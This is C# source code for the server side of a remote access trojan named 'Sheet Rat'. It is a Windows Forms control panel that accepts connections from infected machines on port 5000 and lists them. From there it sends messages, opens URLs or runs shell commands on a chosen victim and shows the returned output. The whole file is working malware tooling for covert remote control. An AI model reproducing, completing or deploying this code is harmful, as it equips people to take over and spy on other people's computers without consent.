using System.Net;
using System.Net.Sockets;
using MetroFramework.Forms;
using System.Windows.Forms;
using System.IO;

namespace Server;

public partial class Form1 : MetroForm
{
    public Form1()
    {
        this.Text = "Sheet Rat [recode from 0]";
        this.Size = new Size(1303, 400);
        this.Theme = MetroFramework.MetroThemeStyle.Dark;

        var listView = new ListView();
        listView.Dock = DockStyle.Fill;
        listView.View = View.Details;
        listView.Columns.Add("IP", 100);
        listView.Columns.Add("ID", 100);
        listView.ContextMenuStrip = new ContextMenuStrip();
        listView.ContextMenuStrip.Items.Add("MSG", null, (s,e) => Send(listView, "MSG:"));
        listView.ContextMenuStrip.Items.Add("URL", null, (s, e)=> Send(listView, "URL:"));
        listView.ContextMenuStrip.Items.Add("CMD", null, (s,e) => Send(listView, "CMD:"));
        listView.MouseDown += (s, e) =>
        {
            if (e.Button == MouseButtons.Right)
            {
                var item = listView.GetItemAt(e.X, e.Y);
                if (item != null) item.Selected = true;
            };
        };
        this.Controls.Add(listView);
        Task.Run(async () => {
            var server = new TcpListener(IPAddress.Any, 5000);
            server.Start();
            while (true)
            {
                var client = await server.AcceptTcpClientAsync();
                _ = Task.Run(async () =>
                {
                    var reader = new StreamReader(client.GetStream());
                    var writer = new StreamWriter(client.GetStream()) { AutoFlush = true };
                    var hello = await reader.ReadLineAsync();
                    if (hello != null && hello.StartsWith("USR:"))
                    {
                        var row = new ListViewItem("127.0.0.1");
                        row.SubItems.Add(hello.Substring(4));
                        row.Tag = writer;
                        Invoke(new Action(() => listView.Items.Add(row)));
                        while (true)
                        {
                            string? line = await reader.ReadLineAsync();
                            if (line == null) break;
                            if (line.StartsWith("OUT:"))
                            {
                                string output = line.Substring(4).Replace("\\n", "\n");
                                Invoke(new Action(() => MessageBox.Show(output, "CMD")));
                            }
                        }
                        Invoke(new Action(() => row.Remove()));
                    }
                });
                
            }
    });

    void Send(ListView lv, string prefix)
    {
        if (lv.SelectedItems.Count == 0) return;
        var text = Microsoft.VisualBasic.Interaction.InputBox("Введите текст:", "Сервер", "");
        if (!string.IsNullOrEmpty(text))
            ((StreamWriter)lv.SelectedItems[0].Tag).WriteLine(prefix + text);
    }
}

}